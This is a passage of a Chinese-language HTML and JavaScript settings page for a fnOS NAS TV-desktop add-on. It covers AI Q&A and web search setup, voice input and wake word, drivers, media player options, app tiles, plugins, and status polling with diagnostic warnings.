    <input type="text" id="aiModel" placeholder="gpt-4o-mini / qwen-plus / qwen2.5:7b"
           style="flex:1;min-width:280px">
    <button id="aiProbe" class="ghost">测试连接</button>
    <button id="aiModels" class="ghost">获取模型</button>
    <span class="hint" id="aiProbeMsg"></span></div>
  <div class="row" id="aiModelRow" style="display:none"><label>可选模型</label>
    <input type="text" id="aiModelFilter" placeholder="筛选（模糊）"
           style="max-width:180px" oninput="aiFilterModels()">
    <select id="aiModelSel" style="flex:1;min-width:260px"></select>
    <span class="hint" id="aiModelCount"></span></div>
  <div class="row"><label>思考强度</label>
    <select id="aiReasoning" style="min-width:170px">
      <option value="low">低（默认，最快）</option>
      <option value="medium">中</option>
      <option value="high">高（想得久）</option>
      <option value="off">关闭思考</option>
      <option value="auto">交给服务端默认</option>
    </select>
    <span class="hint">带思考的模型（deepseek-flash 等）默认只给低档</span></div>
  <div class="row"><label>联网搜索</label>
    <select id="aiSearchMode" style="min-width:220px">
      <option value="server">服务端搜索（DeepSeek 自带，带引用）</option>
      <option value="local">本机检索（自己查好再交给模型）</option>
      <option value="off">关闭（只靠模型自己）</option>
    </select>
    <span class="hint" id="aiSearchMsg">服务端搜索在 DeepSeek 那边执行，搜不搜由模型判断；实测问天气 2.7 秒、常识题 1.2 秒</span></div>
  <div class="row"><label>本机检索源</label>
    <select id="aiSearchEngine" style="min-width:150px">
      <option value="auto">自动挑（有 key 优先）</option>
      <option value="tavily">Tavily（要 key）</option>
      <option value="bocha">博查（要 key，中文好）</option>
      <option value="searxng">SearXNG（自建实例）</option>
      <option value="so">360 搜索（免 key）</option>
      <option value="baidu">百度（免 key，慢）</option>
    </select>
    <span class="hint">只有「本机检索」用到；免 key 用 360，实测 0.5 秒</span></div>
  <div class="row"><label></label>
    <input type="text" id="aiSearchKey" placeholder="搜索 API 密钥（Tavily / 博查，留空=不改）"
           style="flex:1;min-width:280px">
    <span class="hint" id="aiSearchKeyHint"></span></div>
  <div class="row"><label></label>
    <input type="text" id="aiSearchBase" placeholder="SearXNG 实例地址（自建才填，如 http://127.0.0.1:8080）"
           style="flex:1;min-width:280px">
    <input type="text" id="aiCity" placeholder="问答默认城市（如 成都）" style="max-width:180px">
    <span class="hint">问天气时本机先查 Open-Meteo 拿实况（免 key），插件用自己的城市配置，两边互不影响</span></div>
  <div class="row"><label>系统提示</label>
    <input type="text" id="aiPrompt" placeholder="留空=默认（回答简短、适合电视一屏读完）"
           style="flex:1;min-width:280px"></div>
  <div class="row"><label></label>
    <button id="aiSave">保存</button>
    <span class="hint" id="aiSaveMsg"></span></div>
  <div id="aiLog" class="chat"><span class="hint">还没有对话。下面输入问题，或从电视上用语音提问。</span></div>
  <div class="row" style="margin-top:10px">
    <label>提问</label>
    <input type="text" id="aiQ" placeholder="例如：帮我列三条本周要注意的备份事项"
           style="flex:1;min-width:240px" onkeydown="if(event.key==='Enter')aiSend()">
    <button id="aiSend">发送</button>
    <button id="aiClear" class="ghost">清空</button>
  </div>
  <div id="aiMsg" class="hint">走你填的外部接口，本机不再装任何 AI 命令行工具。</div>
</div>

<div class="card" data-tab="apps">
  <h2>回答语音</h2>
  <div class="row">
    <label>当前</label><span id="ttSt" class="badge b-off">读取中</span>
    <span class="hint" id="ttNote"></span>
  </div>
  <div class="row"><label>音色</label>
    <select id="ttVoice" style="flex:1;min-width:300px"></select>
    <button id="ttSave">保存</button>
    <button id="ttTest" class="ghost">在电视上试听</button>
    <span class="hint" id="ttMsg"></span></div>
  <p class="hint">回答走微软神经语音（播音腔），一句 1~2 秒出声；断网自动退回本机机械音。
    换音色只影响之后的回答，不用重启桌面。试听会直接在电视上念一句。</p>
</div>

<div class="card" data-tab="basic">
  <h2>安装配置</h2>
  <div class="row"><label>登录用户名</label><input type="text" id="user" placeholder="留空=自动"></div>
  <div class="row"><label>桌面声音</label><input type="checkbox" id="audio"><span class="hint">PulseAudio + 音量控制面板</span></div>
  <div class="row"><label>允许 root 登录</label><input type="checkbox" id="rootlogin"><span class="hint">不建议，仅排障时开启</span></div>
  <div class="row"><label>开机自启</label><input type="checkbox" id="autostart"></div>
  <div class="row">
    <label>桌面息屏</label>
    <select id="idleSec">
      <option value="0">不自动息屏</option>
      <option value="300">5 分钟</option>
      <option value="600">10 分钟（默认）</option>
      <option value="900">15 分钟</option>
      <option value="1200">20 分钟</option>
      <option value="1800">30 分钟</option>
      <option value="3600">60 分钟</option>
    </select>
    <span class="hint">遥控器闲置这么久、并且没有视频在播才关屏（真关 DPMS，显示器进待机，不是画一层黑窗）；
      按任意键、手机遥控、说话都能唤醒。改完 10 秒内生效，不用重启桌面。</span>
  </div>
  <div class="row"><label>依赖服务</label><input type="checkbox" id="stopdeps"><span class="hint">关闭桌面时一并停用「会把桌面拉起来」的服务（如 x11vnc 远程桌面）</span></div>
  <div class="row"><label>面板密码</label><input type="password" id="pwd" placeholder="留空=保持原密码"><span class="hint">登录账号固定 <code>admin</code>；首次安装默认密码 <code>123456789</code>，不改成别的就只开放改密页</span></div>
  <div class="row"><label>NAS 账号</label><input type="text" id="nasUser" placeholder="飞牛 NAS 登录用户名（所有应用共用）"></div>
  <div class="row"><label>NAS 密码</label><input type="password" id="nasPass" placeholder="留空=保持原密码"></div>
  <div class="row" id="nasStateRow" style="display:none">
    <label></label>
    <span class="hint" id="nasState" style="max-width:620px;line-height:1.6"></span>
  </div>
  <div class="row" style="align-items:flex-start">
    <label></label>
    <span class="hint" style="max-width:620px;line-height:1.6">这是电视桌面<b>所有应用共用的通行令牌</b>：启动器用它在本机后台登录 NAS、把会话 cookie 注入电视浏览器。
      影视 / 音乐 / 相册，以及所有走飞牛统一网关的第三方应用（例如节点小宝）都靠它才能打开；会话过期会自动续期，电视上不用再输账号。
      留空则只有「自建入口」能用，第三方网关应用会显示 invalid token。</span>
  </div>
  <div class="row">
    <label>操作</label>
    <button id="btnSave">保存配置</button>
    <button id="btnInstall" class="ghost">开始安装 / 补装</button>
    <div class="bar"><i id="barfill"></i></div>
    <span id="pct" class="sub">0%</span>
  </div>
  <div id="msg2"></div>
</div>

<div class="card" data-tab="basic">
  <h2>环境状态</h2>
  <table id="tbl"></table>
</div>

<div class="card" data-tab="basic">
  <h2>视频 / 音频驱动</h2>
  <div class="row">
    <label>视频硬解</label><span id="hwv" class="badge b-off">检测中</span>
    <label style="min-width:auto;margin-left:18px">音频驱动</label><span id="hwa" class="badge b-off">检测中</span>
    <span id="hwtime" class="sub"></span>
  </div>
  <table id="hwtbl" style="margin-top:6px"></table>
  <div id="hwraw" style="margin-top:10px;font-size:13px"></div>
  <div id="hwmsg" style="margin-top:10px;font-size:13px"></div>
  <div class="row" style="margin-top:10px">
    <label>操作</label>
    <button id="hwFix">检测并安装驱动</button>
    <button id="hwCheck" class="ghost">仅重新检测</button>
    <button id="hwRoll" class="ghost">回滚到上一个正常驱动</button>
    <span id="hwop" class="sub"></span>
  </div>
  <p class="hint">视频硬解靠 VAAPI 驱动。系统升级、或别的媒体服务（例如飞牛自己的 mediasrv）都可能把这个驱动文件覆盖成与 libva 版本对不上的版本，之后播放器会<b>静默回落软解</b>——画面照常、CPU 却翻几倍。
    首次安装时这里会自动检测并修好；升级后发现不对，点「检测并安装驱动」即可。「回滚」用的是本地备份的上一份正常驱动，断网也能退回去。</p>
</div>


<div class="card" data-tab="media">
  <h2>影视TV 设置</h2>
  <p class="hint">电视上的「影视TV」自己有一份配置，这里改了以后到电视上重开一次「影视TV」就生效；保存时会写到桌面用户的家目录（<code id="tvPath">-</code>），密码只存在电视本机，不回传到页面。</p>
  <div class="row">
    <label>当前状态</label><span id="tvState" class="badge b-off">读取中</span>
    <span id="tvWho" class="sub"></span>
  </div>
  <div class="row">
    <label>服务器地址</label>
    <input type="text" id="tvServer" placeholder="http://127.0.0.1:5666" style="min-width:320px">
    <span class="hint">飞牛影视服务的地址，本机就是 127.0.0.1:5666</span>
  </div>
  <div class="row">
    <label>账号</label>
    <input type="text" id="tvUser" placeholder="飞牛 NAS 用户名" style="width:200px">
    <label style="min-width:auto;margin-left:12px">密码</label>
    <input type="password" id="tvPass" placeholder="留空 = 不修改" style="width:200px">
    <button id="tvLogin" class="ghost">测试并登录</button>
  </div>
  <div class="row">
    <label>解码偏好</label>
    <select id="tvDecode">
      <option value="auto">自动（有硬解就用硬解）</option>
      <option value="hw">强制硬解（VAAPI）</option>
      <option value="sw">强制软解（不占硬解通路）</option>
    </select>
    <span class="hint">硬解崩、花屏时选「强制软解」；CPU 吃满先确认驱动是否正常</span>
  </div>
  <div class="row">
    <label>清晰度偏好</label>
    <select id="tvQuality">
      <option value="auto">自动 / 原画直连（推荐）</option>
      <option value="1080">1080p（服务端转码）</option>
      <option value="720">720p</option>
      <option value="480">480p</option>
    </select>
    <span class="hint">原画直连不转码、起播最快；选具体档位走服务端转码，省带宽</span>
  </div>
  <div class="row">
    <label>画面比例</label>
    <select id="tvAspect">
      <option value="default">跟随片源（默认）</option>
      <option value="16:9">强制 16:9</option>
      <option value="4:3">强制 4:3</option>
      <option value="21:9">强制 21:9</option>
    </select>
    <label style="min-width:auto;margin-left:12px">声道</label>
    <select id="tvChan">
      <option value="auto">自动</option>
      <option value="stereo">立体声</option>
      <option value="5.1">5.1 声道</option>
    </select>
  </div>
  <div class="row">
    <label>电影音频直通</label>
    <select id="tvSpdif">
      <option value="0">关（解码成 PCM 再输出）</option>
      <option value="1">开（源码透传 / bitstream：AC3 · EAC3 · DTS · DTS-HD · TrueHD 原码送功放）</option>
    </select>
  </div>
  <p class="hint">源码透传只在 HDMI 接功放或回音壁时才有意义：音频原码交给对方解码，
  片源的 5.1 / 7.1 / 全景声才不会被压成两声道。走 3.5mm 模拟口或显示器自带喇叭时，
  影视TV 会自己退回 PCM 输出（不会突然没声音），起播时右下角也会提示一句。
  开启后从下一次起播开始生效，换片、重开「影视TV」都沿用这个设置。</p>
  <div class="row">
    <label>图像模式</label>
    <select id="tvImage">
      <option value="auto">自动</option>
      <option value="sdr">SDR（亮度裁剪）</option>
      <option value="hdr">HDR（色调映射）</option>
    </select>
    <label style="min-width:auto;margin-left:12px">播放行为</label>
    <select id="tvNext">
      <option value="1">播完自动连播下一集</option>
      <option value="0">播完停下</option>
    </select>
    <label style="min-width:auto;margin-left:12px">播放信息</label>
    <select id="tvInfo">
      <option value="0">不显示</option>
      <option value="1">显示（码率 / 分辨率）</option>
    </select>
  </div>
  <div class="row">
    <label>字幕语言</label>
    <input type="text" id="tvSubLang" placeholder="zh-CN、en，留空 = 自动" style="width:180px">
    <label style="min-width:auto;margin-left:12px">音轨语言</label>
    <input type="text" id="tvAudLang" placeholder="zh-CN、en，留空 = 自动" style="width:180px">
  </div>
  <div class="row">
    <label>操作</label>
    <button id="tvSave">保存影视TV设置</button>
    <button id="tvLogout" class="ghost">退出登录</button>
    <span class="hint">改完服务器/账号要重新登录一次；电视上不用再输账号密码</span>
  </div>
  <div id="tvMsg"></div>
</div>
<div class="card" data-tab="apps">
  <h2>电视桌面应用</h2>
  <div id="tvWarn"></div>
  <p class="hint">默认只有影视TV、直播、相册这三个。应用不会自动出现：新装的应用要在下面「添加已安装应用」里加进来，加了才上电视。首页固定 5 个格子：没选的格子在电视上显示「未添加」虚线占位，按 OK 会提示来这里添加；其余应用都在电视上的「全部应用」页。</p>
  <h3 style="margin:16px 0 8px;font-size:16px">首页（最多 5 个）</h3>
  <table id="homeSlots" style="margin-bottom:10px"></table>
  <div class="row" style="margin-bottom:6px">
    <button id="homeSave" class="ghost">保存首页设置</button>
    <span class="hint">改完下拉框可直接点这里；也可以等它自动保存（选完约 0.6 秒生效）</span>
  </div>
  <div id="homeMsg" style="margin-bottom:10px"></div>
  <h3 style="margin:16px 0 8px;font-size:16px">全部应用（电视上的第二页）</h3>
  <table id="listApps" style="margin-bottom:10px"></table>
  <div class="row">
    <label>添加已安装应用</label>
    <select id="addSel" style="min-width:220px"></select>
    <button id="tvAdd" class="ghost">加入列表</button>
    <button id="tvAppSave" class="ghost">保存</button>
  </div>
  <div class="row">
    <label>添加原生应用</label>
    <input type="text" id="natName" placeholder="名称" style="min-width:120px">
    <input type="text" id="natCmd" placeholder="启动命令，如 /usr/local/bin/my-tv-app" style="min-width:320px">
    <button id="natAdd" class="ghost">加入列表</button>
    <span class="hint">原生入口不加载网页：点磁贴直接起进程，退出后自动回电视首页</span>
  </div>
  <div id="tvMsg"></div>
</div>
</div>

<div class="card" data-tab="apps">
  <h2>手机遥控</h2>
  <p class="hint">手机 App 第一次连电视要在同一局域网里「扫设备」。为了不让同网段随便一台机器都能遥控，电视默认只在开机后的前 10 分钟接受新设备配对；之后要给新手机配，点下面的按钮开一个 2 分钟的窗口（老手机连过的不受影响）。</p>
  <div class="row">
    <button id="pairOpen" class="ghost">允许新手机配对（2 分钟）</button>
    <span id="pairState" class="sub">读取中</span>
  </div>
  <div id="pairMsg"></div>
</div>

<div class="card" data-tab="apps">
  <h2>直播源</h2>
  <p class="hint">电视上「直播」应用用的聚合源地址。在这里填一次并保存，电视打开「直播」会自动使用，遥控器不用再输入。</p>
  <div class="row">
    <label>聚合源地址</label>
    <input type="text" id="liveSrc" placeholder="http://example.com/iptv.m3u" style="min-width:420px">
    <button id="liveSave">保存并校验</button>
  </div>
  <div class="row"><label>当前状态</label><span id="liveState" class="sub">读取中</span></div>
  <div id="liveMsg"></div>
</div>

<div class="card" data-tab="apps">
  <h2>语音输入</h2>
  <p class="hint">电视应用页的虚拟键盘上有「语音」键（键盘 F8 也可以）：说中文，停顿约 1 秒自动结束，识别结果直接写进当前输入框。录音与识别都在电视本机完成，面板这里只配引擎。Vosk 中文小模型（66MB）随包装好，任何情况下都能兜底；想要更准、带标点，去下面「语音模型」里下载 SenseVoice，装好后「自动」会优先用它。也可以填自己的 OpenAI 兼容识别接口。</p>
  <div class="row">
    <label><input type="checkbox" id="voiceOn" style="width:auto"> 启用语音输入</label>
    <label>识别引擎</label>
    <select id="voiceEngine">
      <option value="auto">自动（有 HTTP 地址就用 HTTP，否则 SenseVoice → 内置 Vosk）</option>
      <option value="sensevoice">本机 SenseVoice（需下载，更准、带标点）</option>
      <option value="http">HTTP（OpenAI 兼容 /v1/audio/transcriptions）</option>
      <option value="command">本机命令（{wav} 占位）</option>
      <option value="vosk">本地 Vosk 模型（随包内置，兜底）</option>
    </select>
  </div>
  <div class="row">
    <label>识别服务地址</label>
    <input type="text" id="voiceUrl" placeholder="http://192.168.1.12:8000/v1/audio/transcriptions" style="min-width:420px">
    <label>模型</label>
    <input type="text" id="voiceModel" placeholder="whisper-1" style="width:130px">
  </div>
  <div class="row">
    <label>API Key</label>
    <input type="password" id="voiceKey" placeholder="留空 = 不修改" style="min-width:240px">
    <label>语言</label>
    <input type="text" id="voiceLang" placeholder="zh" style="width:70px">
  </div>
  <div class="row">
    <label>本机命令</label>
    <input type="text" id="voiceCmd" placeholder="如 whisper-cli -f {wav} --language zh" style="min-width:420px">
  </div>
  <div class="row">
    <label>Vosk 模型目录</label>
    <input type="text" id="voiceVosk" placeholder="/usr/local/share/fnos-tv/vosk-model-small-cn-0.22" style="min-width:360px">
    <span class="hint">留空 = 随包内置那份</span>
    <label>麦克风设备</label>
    <input type="text" id="voiceDevice" placeholder="留空 = 系统默认" style="min-width:220px">
  </div>
  <div class="row">
    <label>收音灵敏度</label>
    <input type="number" id="voiceThreshold" min="-80" max="0" step="1" value="-38" style="width:80px">
    <span class="hint">dB，越大越灵敏；安静房间 -38，噪音大用 -46</span>
    <label>停顿结束</label>
    <select id="voiceSilence">
      <option value="900">0.9 秒</option>
      <option value="1200">1.2 秒（推荐）</option>
      <option value="1800">1.8 秒</option>
      <option value="3000">3 秒（唤醒默认）</option>
    </select>
    <button id="voiceSave">保存语音设置</button>
  </div>
  <div class="row"><label>当前状态</label><span id="voiceState" class="sub">读取中</span></div>
  <div id="voiceMsg"></div>
</div>

<div class="card" data-tab="apps">
  <h2>语音模型</h2>
  <p class="hint">Vosk 中文小模型随包装好，兜底用；SenseVoice 识别更准、带标点（中英日韩粤），模型 239MB + 推理库 14MB，需要在这里点下载。下载先写临时文件，sha256 校验通过才装进系统目录；装好后「自动」引擎优先用它，换回 Vosk 只需点一下。</p>
  <div id="vmList"><div class="hint">读取中…</div></div>
  <div class="row" id="vmProgRow" style="display:none">
    <label>进度</label>
    <div class="bar"><i id="vmBar"></i></div>
    <span id="vmPct" class="sub">0%</span>
    <button id="vmCancel" class="ghost">取消</button>
  </div>
  <div id="vmMsg"></div>
  <div class="row">
    <label>推理线程</label>
    <input type="number" id="vmThreads" min="1" max="8" step="1" value="3" style="width:80px">
    <span class="hint">SenseVoice 解码线程数，4 核小机器 3 最稳（更多线程内存翻倍、速度提升有限）</span>
    <button id="vmSaveThreads" class="ghost">保存</button>
  </div>
</div>

<div class="card" data-tab="apps">
  <h2>语音唤醒</h2>
  <p class="hint">电视一直听着一个唤醒词（不会录音存盘，只在本地比对几个字）。喊一句「你好飞牛」，桌面回你一句「主人我在」，接着就等同按了遥控器语音键——说完停 3 秒自动结束。录音前会自动做回声消除，电视机自己放的声音不会被当成说话。</p>
  <div class="row">
    <label><input type="checkbox" id="wakeOn" style="width:auto"> 启用语音唤醒</label>
    <label>唤醒词</label>
    <input type="text" id="wakeWord" placeholder="你好飞牛" style="width:180px">
    <label>唤醒回应</label>
    <input type="text" id="wakeReply" placeholder="主人我在" style="width:200px">
  </div>
  <div class="row">
    <label><input type="checkbox" id="wakeAec" style="width:auto"> 回声消除（推荐开）</label>
    <span class="hint">减掉电视自己播放的声音，避免把台词当成唤醒词</span>
    <button id="wakeSave">保存唤醒设置</button>
  </div>
  <div class="row"><label>当前状态</label><span id="wakeState" class="sub">读取中</span></div>
  <div id="wakeMsg"></div>
</div>

<div class="card" data-tab="plugins">
  <h2>桌面插件</h2>
  <p class="hint">一个插件就是一个 <b>.py</b> 文件：开头一个 <b>PLUGIN = {...}</b> 说明自己叫什么、占几格，下面是干活用的代码（<code>from fntv_plugin import Plugin</code>）。
  桌面只负责画格子——插件给「块」，桌面按同一套比例画。可以是一块带图标的应用，也可以是一块纯数据挂件（天气、仪表盘），甚至不带入口。
  装插件：直接在这里上传那个 .py。装好后电视桌面 3 秒内自动出现，不用重启。</p>
  <div class="row">
    <label>安装插件</label>
    <input type="file" id="plFile" accept=".py,.fntvp,.zip" style="width:auto">
    <button id="plUpload">上传并安装</button>
    <span class="hint">只用 Python 标准库；单文件上限 512KB（旧的 zip 包也还能装）</span>
  </div>
  <div id="plMsg"></div>

  <h3 style="margin:18px 0 2px">已安装插件</h3>
  <p class="hint">随包自带三个插件，<b>默认关闭、桌面不显示</b>；点「启用」才出现在电视桌面上，随时可以再关掉。</p>
  <div id="plList"><div class="hint">读取中…</div></div>

  <h3 style="margin:18px 0 2px">首页布局</h3>
  <p class="hint">屏幕等分成 20 格：横 4 排、竖 5 列。按住卡片拖到想要的位置，松手就存；<b>不能重叠、不能越界</b>，插件占几格由插件自己声明。
  电视端 3 秒内跟随，不用重启。<br>
  拖到某个位置就会<b>钉住</b>，之后装插件、加减应用、升级都不会自己挪；想回到默认排法（应用在前、插件往后，从左上角依次排）按下面这个按钮。</p>
  <div class="row" style="margin:8px 0 12px">
    <button class="ghost" onclick="lyReset()">恢复默认布局</button>
    <span class="hint">清掉所有钉住的位置，电视端 3 秒内恢复默认排法</span>
  </div>
  <div id="lyGrid" class="ly-grid"><div class="hint" style="padding:12px">读取中…</div></div>
  <div id="lyMsg"></div>
</div>

<div class="card" data-tab="diag">
  <h2>诊断日志</h2>
  <div id="warn"></div>
  <div class="row">
    <label>登录诊断</label>
    <button id="btnDiag" class="ghost">重新检测登录问题</button>
    <span class="hint">登录失败时点此，抓取会话报错与依赖自检</span>
  </div>
  <pre id="diag">-</pre>
  <div class="row"><label>安装日志</label></div>
  <pre id="log">-</pre>
</div>

<script>
var DES=[["xfce","XFCE（轻量均衡，推荐）"],["gnome","GNOME（现代桌面，功能完整）"],
["tv","fnos TV 电视桌面（遥控器操作）"],
["none","暂不安装桌面"]];
function $(id){return document.getElementById(id);}
function esc(s){var d=document.createElement('div');d.textContent=(s==null?'':s);return d.innerHTML;}
function setIfChanged(el, html, isText){if(!el)return;var cur=isText?el.textContent:el.innerHTML;if(cur!==html){if(isText)el.textContent=html;else el.innerHTML=html;}}
function post(path,obj,cb){
  var x=new XMLHttpRequest();x.open('POST',path,true);
  x.setRequestHeader('Content-Type','application/json');
  x.onload=function(){var r={};try{r=JSON.parse(x.responseText);}catch(e){r={ok:false,error:'响应异常'};}
    if(r.auth_required){location.href=(window._ftvP||function(u){return u})('/login');return;}
    cb&&cb(r);};
  x.send(JSON.stringify(obj||{}));
}
function msg(id,text,ok){var e=$(id);if(e){e.innerHTML='<span class="'+(ok?'ok':'er')+'">'+esc(text)+'</span>';}}

// 安装 / 升级时面板自己会被应用中心停掉再拉起，页面这两三秒到几分钟里所有
// 请求都失败。以前一失败就写死一句红字「无法连接面板服务」，面板回来以后也
// 不重试——真机反馈：装完页面一直停在「桌面已关闭 / 无图形会话 / 无法连接
// 面板服务」，其实桌面早就起来了，得手动刷新才看得到。
var panelOffline=false, panelOfflineSince=0, panelFailStreak=0, panelLastErr='';
function panelOfflineTick(err){
  var now=Date.now();
  panelFailStreak++;
  if(err){panelLastErr=(err&&(err.message||err))||'请求失败';}
  if(!panelOffline){panelOffline=true;panelOfflineSince=now;}
  var secs=Math.round((now-panelOfflineSince)/1000);
  var st=$('st');
  if(st){st.textContent='面板重启中';st.className='badge b-busy';}
  setIfChanged($('sess'),'等待面板恢复（已 '+secs+' 秒）',true);
  // 真机上踩过：面板确实回来了，页面却一直停在「重启中」——它只是每 2 秒
  // 重试，会话/缓存里那份旧页面拿到的还是旧响应，永远翻不回来。所以连着失败
  // 5 次（约 10 秒）就自己强制重载一次；同时把最近一次错误原文写出来，
  // 下次再出问题能直接看出是超时，还是拿到了一段非 JSON（例如网关的
  // invalid token 页）。
  if(panelFailStreak>=5&&panelFailStreak%5===0){
    try{
      var last=parseInt(sessionStorage.getItem('fnosTvReloadAt')||'0',10);
      if(!last||now-last>15000){
        sessionStorage.setItem('fnosTvReloadAt',String(now));
        location.reload();
        return;
      }
    }catch(e){ location.reload(); return; }
  }
  setIfChanged($('msg'),'<span class="ok">面板正在重启，恢复后本页会自动更新，不用手动刷新</span>'
    +(panelLastErr?'<br><span class="hint">最近一次错误：'+esc(panelLastErr)+'</span>':''),false);
}
function panelOnline(){
  panelFailStreak=0;panelLastErr='';
  if(!panelOffline)return;
  panelOffline=false;panelOfflineSince=0;
  setIfChanged($('msg'),'<span class="ok">面板已恢复连接</span>',false);
}

function refresh(){
  fetch('/api/status',{credentials:'same-origin'}).then(function(r){
    return r.json();}).then(function(s){
    if(s.auth_required){location.href=(window._ftvP||function(u){return u})('/login');return;}
    panelOnline();
    // 这一段整块兜住异常：以前只因为页面里少了一个元素（历史遗留的
    // 环境状态小字 curDe 早被模板删掉，JS 还在给它赋值），每次 /api/status
    // 成功都在这里抛 TypeError，被末尾的 catch 当成「连不上面板」，于是面板
    // 明明好好的，页面却每一轮都闪回「面板重启中」——真机截图就是这么来的。
    try{
    var st=$('st');
    var LST={'active':'桌面运行中','inactive':'桌面已关闭',
             'deactivating':'正在关闭（卡住）','activating':'正在开启',
             'failed':'启动失败','unknown':'状态未知'};
    st.textContent=LST[s.lightdm_state]||(s.lightdm_active?'桌面运行中':'桌面已关闭');
    st.className='badge '+(s.lightdm_active?'b-on':(s.lightdm_state==='deactivating'?'b-busy':'b-off'));
    var a=$('auto');
    a.textContent=s.lightdm_enabled?'开机自启：开':'开机自启：关';
    a.className='badge '+(s.lightdm_enabled?'b-on':'b-off');
    $('tgt').textContent='默认启动目标：'+(s.default_target||'-');
    $('sess').textContent=(s.sessions&&s.sessions.length)?
      s.sessions.map(function(x){return x.user+' (uid '+x.uid+')';}).join('、'):'无图形会话';
    var w=[];
    if(s.panel_must_change===true) w.push('面板仍在用安装时的默认密码（admin / 123456789），打开面板首页会要求先改密码');
    if(s.systemd_ok===false) w.push('系统管理接口(systemd)无响应，无法执行启停操作，请重启 NAS 恢复');
    if(s.stop_issue) w.push(s.stop_issue);
    if(!s.de_ready) w.push('所选桌面环境（'+s.de_label+'）尚未装齐');
    if(s.tv_launcher_ready===false) w.push('fnos TV 启动器未部署：请点「开始安装 / 补装」，部署 '+
      '/usr/local/bin/fnos-tv-launcher 与会话入口');
    if(s.de_mismatch){var curName=s.running_de;
      SW.forEach(function(x){if(x[0]===s.running_de)curName=x[1];});
      w.push('当前登录的是「'+curName+'」，但面板配置是「'+s.de_label+'」。注销后在登录界面选择对应会话，或点一键切换对齐');}
    if(s.de_session===false) w.push('桌面环境（'+s.de_label+'）缺少登录会话入口（'+
      (s.de_session_file||'未知')+
      '），现在登录会报「未能载入安全会话 / 未能确定安全会话名称」。请点「开始安装 / 补装」修复');
    if(s.de_files_missing&&s.de_files_missing.length)
      w.push('桌面关键文件在磁盘上缺失（'+s.de_files_missing.join('、')+
      '）。系统虽记录为已安装，但文件已不存在，此时登录必定失败。'+
      '请点「开始安装 / 补装」自动重装修复');
    if(s.session_runtime_missing&&s.session_runtime_missing.length)
      w.push('桌面会话缺少运行依赖：'+s.session_runtime_missing.join('、')+
      '，会导致 xfce4-session 启动失败并最终「未能载入安全会话」。'+
      '请点「开始安装 / 补装」修复');
    if(s.lightdm_pullers&&s.lightdm_pullers.length)
      w.push('以下服务依赖并会拉起桌面：'+s.lightdm_pullers.join('、')+
             '（桌面关不掉时开启上方「依赖服务」开关）');
    if(!s.audio_ready) w.push('桌面声音组件未就绪');
    // 声音这块要区分「没装」和「装了但没声」。实测 fnOS 上 pulseaudio 装好了
    // 却起不来，pactl 连不上，桌面里一点声音都没有——只显示一个音量图标
    // 会让用户以为「声音装好了」，实际是完全没输出。
    if(s.audio_state){
      var a=s.audio_state;
      if(!a.running) w.push('声音服务未运行：'+(a.note||'')+
        '。点「开始安装 / 补装」可自动修复');
      else if(a.sinks&&a.sinks.length===0)
        w.push('声音服务在运行但没有输出设备：'+(a.note||''));
    }
    // 驱动是「静默坏」的典型：播放器不报错，只是悄悄改用软解。必须在这里
    // 主动提示，否则用户永远只会觉得「这台 NAS 播 1080p 有点卡」。
    if(s.hw_last&&s.hw_last.video&&s.hw_last.video.ok===false)
      w.push('视频硬解不可用：'+s.hw_last.video.reason+
        '。见下方「视频 / 音频驱动」，点「检测并安装驱动」可自动修复');
    if(s.hw_last&&s.hw_last.audio&&s.hw_last.audio.ok===false)
      w.push('音频驱动异常：'+s.hw_last.audio.reason);
    if(s.conf.root_login==='1'&&!s.root_has_password) w.push('已允许 root 登录但 root 未设置密码，登录会失败');
    if(!s.locale_ok) w.push('zh_CN.UTF-8 locale 未生成');
    if(s.home_ok===false) w.push('登录用户「'+(s.conf.user||'未设置')+
      '」的家目录不属于他本人，lightdm 无法写入 ~/.Xauthority，'+
      '会导致「登录后黑屏弹回登录界面」。请点「开始安装 / 补装」自动修复');
    if(s.apt_issue&&s.apt_issue.length)
      w.push('上次安装失败原因：'+s.apt_issue.join(' '));
    setIfChanged($('warn'),w.length?('<div class="warn">提示：'+w.map(esc).join('；')+'</div>'):'',false);
    if(s.login_diag&&s.login_diag.length)
      setIfChanged($('diag'),s.login_diag.join('\\n'),true);
    else setIfChanged($('diag'),'-',true);

    var deTxt=s.de_label+(s.de_ready?'（已就绪）':'（未装齐）');
    if(s.de_files_missing&&s.de_files_missing.length)
      deTxt=s.de_label+'（文件缺失 '+s.de_files_missing.length+' 项，无法登录）';
    var t=[['桌面环境',deTxt],
      ['X 与 LightDM',s.base_ready?'已就绪':'未安装'],
      ['开机自启',s.lightdm_enabled?'已开启':'已关闭'],
      ['桌面声音',(s.audio_ready?'PulseAudio 已就绪':'未就绪（缺 PulseAudio 或未配置完成）')+(s.audio_sinks&&s.audio_sinks.length?('，输出设备 '+s.audio_sinks.length+' 个'):'')],
      ['依赖服务的服务',(s.lightdm_pullers&&s.lightdm_pullers.length)?s.lightdm_pullers.join('、'):'无'],
      ['默认启动目标',s.default_target||'-'],
      ['图形会话',(s.sessions&&s.sessions.length)?s.sessions.map(function(x){return x.user;}).join('、'):'无'],
      ['应用版本',s.version]];
    setIfChanged($('tbl'),t.map(function(r){return '<tr><td>'+esc(r[0])+'</td><td>'+esc(r[1])+'</td></tr>';}).join(''),false);

    var ops=s.ops||{};
    if(ops.action&&!ops.running&&ops.ok===false){
      msg('msg',ops.action==='stop'?'桌面未能关闭：':'桌面未能开启：'+ops.error,false);
    }else if(ops.action&&!ops.running&&ops.ok===true){
      msg('msg',ops.action==='stop'?'桌面已关闭':'桌面已开启',true);
    }
    if(ops.running){doing(true);}else{doing(false);}

    var ins=s.install||{};
    $('barfill').style.width=(ins.progress||0)+'%';
    $('pct').textContent=(ins.progress||0)+'% '+(ins.step||'');
    setIfChanged($('log'),s.log||'-',true);
    if(ins.state==='running'){$('btnInstall').disabled=true;}
    else $('btnInstall').disabled=false;
    if(ins.state==='running'&&!ops.running&&!panelOffline&&!$('msg').textContent)
      msg('msg','正在安装：桌面会在安装完成后自动启动',true);
    if(ins.state==='done'&&$('msg').textContent.indexOf('正在启动安装任务')>=0)
      msg('msg','安装完成（100%），桌面正在接管显示器',true);
    }catch(err){
      console.error('refresh:',err);
      setIfChanged($('warn'),'<div class="warn">页面渲染报错（面板本身是好的）：'+esc(err&&err.message||err)+'</div>',false);
    }
    }).catch(function(e){panelOfflineTick(e);});
}

function loadConf(){
  fetch('/api/config',{credentials:'same-origin'}).then(function(r){return r.json();})
  .then(function(c){
    if(c.auth_required){location.href=(window._ftvP||function(u){return u})('/login');return;}
    $('user').value=c.user||'';
